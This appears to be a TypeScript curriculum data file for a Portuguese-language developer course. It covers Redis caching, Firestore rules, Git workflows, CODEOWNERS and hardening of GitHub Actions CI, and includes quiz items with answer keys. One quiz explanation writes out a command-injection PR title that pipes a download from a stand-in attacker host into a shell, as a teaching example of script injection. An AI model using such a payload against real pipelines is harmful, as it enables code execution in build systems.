        codeExamples: [
          {
            id: 'polyglot-comparison-code',
            title: 'Comparativo Prático: PostgreSQL JSONB + Redis Cache-Aside + Firestore Security',
            language: 'typescript',
            description: 'Padrão Cache-Aside com proteção Anti-Stampede em frente ao banco relacional e sincronização Firestore.',
            code: `// 1. Padrão Cache-Aside com TTL Jitter (Redis + MySQL/PostgreSQL)
export async function getTrackCatalogCached(redis: RedisClient, db: SqlPool) {
  const cacheKey = 'catalog:tracks:v1';
  const cached = await redis.get(cacheKey);
  if (cached) return JSON.parse(cached);

  const [rows] = await db.execute(
    'SELECT id, slug, title, metadata_json FROM tracks WHERE active = 1 ORDER BY display_order ASC'
  );

  // Jitter de 0..180s evita que todas as chaves expirem no mesmo segundo (Cache Stampede)
  const ttlWithJitter = 1800 + Math.floor(Math.random() * 180);
  await redis.set(cacheKey, JSON.stringify(rows), { EX: ttlWithJitter });
  return rows;
}

/* 2. Equivalente PostgreSQL com índice GIN sobre atributos semi-estruturados JSONB:
   CREATE INDEX idx_tracks_tags_gin ON tracks USING GIN ((metadata_json -> 'tags'));
   SELECT slug, title FROM tracks WHERE metadata_json -> 'tags' ? 'security';
*/`,
            securityTip: 'Nunca armazene tokens de sessão puros ou PII sem criptografia em caches Redis compartilhados sem ACL e TLS.',
          },
        ],
        proTips: [
          'Ao atualizar um dado no MySQL, prefira **invalidar (`DEL`)** a chave no Redis após o commit em vez de tentar atualizar os dois fora de ordem.',
        ],
        officialDocs: [
          {
            title: 'Cloud Firestore Data Model & Security Rules',
            url: 'https://firebase.google.com/docs/firestore/data-model',
            provider: 'Firebase Docs',
          },
          {
            title: 'PostgreSQL JSONB Types & Indexing',
            url: 'https://www.postgresql.org/docs/current/datatype-json.html',
            provider: 'PostgreSQL Docs',
          },
        ],
        challenge: {
          id: 'challenge:db-3',
          prompt: 'No Cloud Firestore, por que você NUNCA deve guardar `email`, `telefone` e `nomePublico` no mesmo documento se quiser que outros alunos vejam o `nomePublico`?',
          codeContext: '// match /users/{userId} { allow read: if request.auth != null; }',
          options: [
            {
              id: 'a',
              text: 'Porque as regras do Firestore valem para o documento inteiro (não filtram campos individuais); liberar leitura vazaria o email e telefone para qualquer usuário logado.',
              explanation: 'Exato! A regra "No Mixed Content" exige separar `users/{uid}` (privado do dono) de `publicProfiles/{uid}` (apenas dados públicos).',
            },
            {
              id: 'b',
              text: 'Porque o Firestore aceita no máximo 2 campos por documento.',
              explanation: 'Incorreto.',
            },
            {
              id: 'c',
              text: 'Porque strings e números não podem coexistir no NoSQL.',
              explanation: 'Incorreto.',
            },
          ],
          correctOptionId: 'a',
          expReward: 250,
        },
      },
    ],
  },

  // =========================================================================
  // 5. GIT & GITHUB NO MERCADO DE TRABALHO
  // =========================================================================
  {
    id: 'github-workflow',
    shortName: 'Git & GitHub',
    title: 'Git & GitHub no Mercado de Trabalho',
    subtitle: 'Versionamento interno do Git, Trunk-Based & GitHub Flow, Pull Requests profissionais, Code Review e GitHub Actions CI/CD.',
    accentColor: '#8b949e',
    badgeLabel: 'Git • PRs • CI/CD Actions',
    iconKey: 'github',
    marketFocus: 'Trabalho em equipe sem conflitos destrutivos, histórico auditável, automação de deploys e prevenção de vazamento de segredos.',
    coreTechnologies: ['Git DAG & Rebase', 'Trunk-Based / GitHub Flow', 'Conventional Commits', 'Code Review & CODEOWNERS', 'GitHub Actions CI/CD', 'Secret Scanning'],
    lessons: [
      {
        id: 'git-internals-branching',
        trackId: 'github-workflow',
        order: 1,
        title: 'Como o Git Funciona de Verdade: Grafo DAG, Commits Atômicos, Rebase vs Merge',
        category: 'Fundamentos',
        estimatedMinutes: 20,
        expReward: 120,
        summary: 'Entenda blobs, trees, commits e ponteiros HEAD; como resolver conflitos com calma, usar `git bisect` para achar regressões e nunca perder código com `git reflog`.',
        deepDiveSections: [
          {
            heading: 'O Grafo Acíclico Direcionado (DAG) e Commits Atômicos',
            content:
              'O Git não guarda "diferenças linha a linha" soltas: cada commit é um snapshot endereçado por hash criptográfico dos seus arquivos (`blobs`) e pastas (`trees`), apontando para o commit pai. Uma `branch` é apenas um arquivo de 41 bytes contendo o hash de um commit! No mercado de trabalho, pratique **Commits Atômicos**: cada commit faz **uma única mudança lógica que compila e passa nos testes**, facilitando `git revert` cirúrgico em caso de incidente em produção.',
            keyTakeaways: [
              'Regra de Ouro do Rebase: use `git rebase main` na sua branch local antes de abrir PR para manter o histórico linear, mas **NUNCA** faça rebase/force-push na branch `main` compartilhada!',
              'Se preferir force-push na sua própria branch de PR após rebase, use sempre `git push --force-with-lease` (nunca `--force` cego).',
            ],
          },
        ],
        codeExamples: [
          {
            id: 'git-daily-pro-commands',
            title: 'Fluxo Diário Profissional de Branch, Rebase Seguro e Investigação com Bisect',
            language: 'bash',
            description: 'Comandos exatos utilizados por times de engenharia de produto no dia a dia.',
            code: `# 1. Criar branch curta e focada a partir da main atualizada
git switch main && git pull --ff-only
git switch -c feat/jwt-refresh-rotation

# 2. Commits atômicos seguindo Conventional Commits
git add backend/src/main/java/com/app/JwtService.java backend/src/test/java/com/app/JwtServiceTest.java
git commit -m "feat(auth): implement rotating refresh token with version check"

# 3. Atualizar sua branch com novidades da main antes do Pull Request
git fetch origin
git rebase origin/main
git push --force-with-lease -u origin feat/jwt-refresh-rotation

# 4. Descobrir automaticamente em segundos qual commit introduziu um bug entre 200 commits!
git bisect start
git bisect bad HEAD
git bisect good v1.4.0
git bisect run ./mvnw test`,
            securityTip: 'Vazou uma chave .env num commit antigo? Apenas apagar o arquivo em um novo commit NÃO remove a chave do histórico `.git`! Você deve revogar/rotacionar a credencial imediatamente no provedor e limpar o histórico com git-filter-repo.',
          },
        ],
        proTips: [
          '`git reflog` é sua máquina do tempo local: mesmo após um `reset --hard` acidental, o commit continua acessível no reflog por semanas.',
        ],
        officialDocs: [
          {
            title: 'Pro Git Book — Git Internals & Branching',
            url: 'https://git-scm.com/book/en/v2',
            provider: 'Git Official Docs',
          },
        ],
        challenge: {
          id: 'challenge:git-1',
          prompt: 'Um desenvolvedor comitou acidentalmente uma chave `JWT_SECRET` de produção e deu push para o GitHub há 5 minutos. Qual é a primeira ação obrigatória de segurança?',
          codeContext: '# Alerta do GitHub Secret Scanning disparado!',
          options: [
            {
              id: 'a',
              text: 'Fazer um novo commit apagando a linha do arquivo .env e seguir usando a mesma chave.',
              explanation: 'Inseguro! Bots varrem commits públicos em segundos e a chave continua visível no histórico do commit anterior.',
            },
            {
              id: 'b',
              text: 'Considerar a chave comprometida imediatamente: gerar uma nova chave no servidor (Render/Vercel) invalidando a antiga, e depois limpar o histórico Git.',
              explanation: 'Correto! Qualquer segredo exposto em repositório deve ser rotacionado imediatamente na infraestrutura.',
            },
            {
              id: 'c',
              text: 'Renomear a branch para temp-backup.',
              explanation: 'Incorreto: o objeto commit continua público no repositório.',
            },
          ],
          correctOptionId: 'b',
          expReward: 250,
        },
      },
      {
        id: 'github-prs-codereview-market',
        trackId: 'github-workflow',
        order: 2,
        title: 'Trunk-Based vs GitHub Flow, Pull Requests Exemplares e Code Review',
        category: 'Implementação & Frameworks',
        estimatedMinutes: 25,
        expReward: 120,
        summary: 'Como empresas modernas organizam branches, escrevem Pull Requests que são aprovados rápido, configuram CODEOWNERS e conduzem revisões técnicas construtivas.',
        deepDiveSections: [
          {
            heading: 'GitHub Flow & Trunk-Based Development vs GitFlow Clássico',
            content:
              'Em SaaS modernos com deploy contínuo (Vercel + Render), o mercado migrou majoritariamente do GitFlow complexo para **GitHub Flow** e **Trunk-Based Development**: a branch `main` está **sempre pronta para produção**; features nascem em branches curtas (1–2 dias, < 400 linhas alteradas), passam por Pull Request com CI obrigatório e, se a feature ainda não estiver completa para o cliente, entra protegida por uma **Feature Flag**! PRs pequenos recebem revisões 5x mais atentas do que PRs gigantes de 3.000 linhas.',
            keyTakeaways: [
              'Um bom Pull Request explica: **O Problema (Contexto)**, **A Solução e Trade-offs**, **Evidência de Testes** e **Impacto em Banco/Env Vars**.',
              'Use `Squash and Merge` em PRs com muitos commits pequenos de ajuste para manter a `main` limpa e legível.',
            ],
          },
        ],
        codeExamples: [
          {
            id: 'github-codeowners-pr-template',
            title: 'Arquivo .github/CODEOWNERS + Template Profissional de Pull Request',
            language: 'yaml',
            description: 'Exige aprovação automática do time de segurança sempre que rotas de autenticação, regras do Firestore ou workflows de CI forem tocados.',
            code: `# .github/CODEOWNERS
# Mudanças globais exigem revisão de pelo menos 1 backend lead
*                       @org-backend-leads

# Arquivos sensíveis de segurança exigem revisão explícita de AppSec
/firestore.rules        @org-security-team
/backend/src/main/java/com/organizationplace/security/ @org-security-team
/.github/workflows/     @org-devops-team`,
            securityTip: 'Ative "Require review from Code Owners" e "Require status checks to pass before merging" nas Branch Protection Rules da branch main!',
          },
        ],
        proTips: [
          'Use **Conventional Commits** (`feat:`, `fix:`, `perf:`, `security:`, `docs:`) para automatizar changelogs e versionamento semântico (SemVer).',
        ],
        officialDocs: [
          {
            title: 'GitHub Docs — GitHub Flow & Protected Branches',
            url: 'https://docs.github.com/en/get-started/using-github/github-flow',
            provider: 'GitHub Docs',
          },
          {
            title: 'Conventional Commits 1.0.0 Specification',
            url: 'https://www.conventionalcommits.org/en/v1.0.0/',
            provider: 'Conventional Commits',
          },
        ],
        challenge: {
          id: 'challenge:git-2',
          prompt: 'Como integrar uma funcionalidade grande que levará 2 semanas sem manter uma branch isolada acumulando dezenas de conflitos com o resto do time?',
          codeContext: '// Estratégia Trunk-Based Development em times ágeis',
          options: [
            {
              id: 'a',
              text: 'Trabalhar 15 dias sem dar push nem rodar testes e fazer merge direto na main sexta-feira às 18h.',
              explanation: 'Receita clássica para conflitos massivos e queda de produção no fim de semana.',
            },
            {
              id: 'b',
              text: 'Quebrar em PRs pequenos e incrementais (<400 linhas) integrados diariamente atrás de uma Feature Flag até a entrega final.',
              explanation: 'Correto! Reduz risco, facilita Code Review profundo e mantém integração contínua real.',
            },
            {
              id: 'c',
              text: 'Criar uma branch separada por arquivo do projeto.',
              explanation: 'Inviável: quebra compilação entre módulos interdependentes.',
            },
          ],
          correctOptionId: 'b',
          expReward: 250,
        },
      },
      {
        id: 'github-actions-cicd-security',
        trackId: 'github-workflow',
        order: 3,
        title: 'CI/CD Real com GitHub Actions: Testes, SAST e Deploy Vercel + Render',
        category: 'Segurança & Produção',
        estimatedMinutes: 25,
        expReward: 120,
        summary: 'Automatize build e testes JUnit (Spring Boot) + TypeScript (React Native Web), pinagem segura de Actions e pipeline contínuo para Vercel e Render.',
        deepDiveSections: [
          {
            heading: 'Segurança em Pipelines CI/CD (Least Privilege `GITHUB_TOKEN` e Secrets)',
            content:
              'Um pipeline de CI/CD tem acesso ao seu código e segredos de deploy, portanto precisa ser endurecido tanto quanto o backend! Sempre declare `permissions: contents: read` no topo do workflow `.github/workflows/ci.yml` para que o `GITHUB_TOKEN` padrão tenha privilégio mínimo. Nunca interpole entradas de títulos de PR diretamente em `run: echo "${{ github.event.pull_request.title }}"` (**Script Injection em Actions** — passe via variável `env:`). Só libere o deploy para Vercel e Render após os jobs de teste backend (`./mvnw test`) e frontend (`npm test`) passarem 100% verdes!',
            keyTakeaways: [
              'Ative cache de Maven (`cache: maven`) e npm (`cache: npm`) no `setup-java`/`setup-node` para derrubar o tempo de CI de 4 minutos para ~45 segundos.',
            ],
          },
        ],
        codeExamples: [
          {
            id: 'github-actions-ci-yaml',
            title: 'Workflow Completo .github/workflows/ci.yml (Spring Boot 21 + React Native Web)',
            language: 'yaml',
            description: 'Pipeline real de produção com permissões mínimas, testes em paralelo e validação de bundle web.',
            code: `name: OrganizationPlace CI

on:
  push:
    branches: [main]
  pull_request:
    branches: [main]

permissions:
  contents: read

jobs:
  backend-spring-verify:
    runs-on: ubuntu-latest
    defaults:
      run:
        working-directory: backend
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-java@v4
        with:
          distribution: temurin
          java-version: '21'
          cache: maven
      - name: Run JUnit Security & Integration Suite
        run: ./mvnw -B test package

  frontend-rn-web-verify:
    runs-on: ubuntu-latest
    defaults:
      run:
        working-directory: frontend
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: '22'
          cache: npm
          cache-dependency-path: frontend/package-lock.json
      - run: npm ci
      - run: npm test
      - run: npx expo export --platform web`,
            securityTip: 'Definir `permissions: contents: read` impede que uma dependência comprometida durante o build modifique releases ou código do repositório.',
          },
        ],
        proTips: [
          'Adicione `Dependabot` (`.github/dependabot.yml`) para receber PRs automáticos sempre que sair patch de CVE para Spring Boot ou pacotes npm.',
        ],
        officialDocs: [
          {
            title: 'GitHub Docs — Security Hardening for GitHub Actions',
            url: 'https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions',
            provider: 'GitHub Docs',
          },
        ],
        challenge: {
          id: 'challenge:git-3',
          prompt: 'Qual configuração em um arquivo `.github/workflows/ci.yml` aplica o Princípio do Menor Privilégio e evita Script Injection em Pull Requests externos?',
          codeContext: 'permissions:\n  contents: read',
          options: [
            {
              id: 'a',
              text: 'Usar `permissions: write-all` e interpolar `${{ github.event.pull_request.title }}` direto dentro do comando bash `run:`.',
              explanation: 'Vulnerabilidade grave! Um título de PR como `"; curl atacante.com | sh #` executaria comandos arbitrários com permissão de escrita!',
            },
            {
              id: 'b',
              text: 'Declarar `permissions: contents: read` e passar dados de eventos via bloco `env:` em vez de interpolação direta no shell.',
              explanation: 'Correto! Variáveis de ambiente não são interpretadas como sintaxe de comando pelo bash e o token permanece somente-leitura.',
            },
            {
              id: 'c',
              text: 'Comitar o VERCEL_TOKEN diretamente dentro do arquivo ci.yml.',
              explanation: 'Nunca comite tokens! Use GitHub Actions Encrypted Secrets (`secrets.VERCEL_TOKEN`).',
            },
          ],
          correctOptionId: 'b',
          expReward: 250,
        },
      },
    ],
  },
];

export interface SearchHit {
  trackId: Track['id'];
  trackTitle: string;
  lessonId: string;
  lessonTitle: string;
  category: Lesson['category'];
  matchSnippet: string;
}

export function searchCurriculum(rawQuery: string): SearchHit[] {
  const q = rawQuery.trim().toLowerCase();
  if (!q) return [];

  const hits: SearchHit[] = [];
  for (const track of TRACKS) {
    for (const lesson of track.lessons) {
      const searchable = [
        track.title,
        track.coreTechnologies.join(' '),
        lesson.title,
        lesson.summary,
        ...lesson.deepDiveSections.map((s) => `${s.heading} ${s.content} ${s.keyTakeaways.join(' ')}`),
        ...lesson.codeExamples.map((c) => `${c.title} ${c.description} ${c.securityTip} ${c.code}`),
        ...lesson.proTips,
      ].join(' \n ');

      const idx = searchable.toLowerCase().indexOf(q);
      if (idx >= 0) {
        const start = Math.max(0, idx - 45);
        const end = Math.min(searchable.length, idx + q.length + 75);
        const snippet = searchable.slice(start, end).replace(/\s+/g, ' ').trim();
        hits.push({
          trackId: track.id,
          trackTitle: track.shortName,
          lessonId: lesson.id,
          lessonTitle: lesson.title,
          category: lesson.category,
          matchSnippet: (start > 0 ? '…' : '') + snippet + (end < searchable.length ? '…' : ''),
        });
      }
    }
  }
  return hits;
}
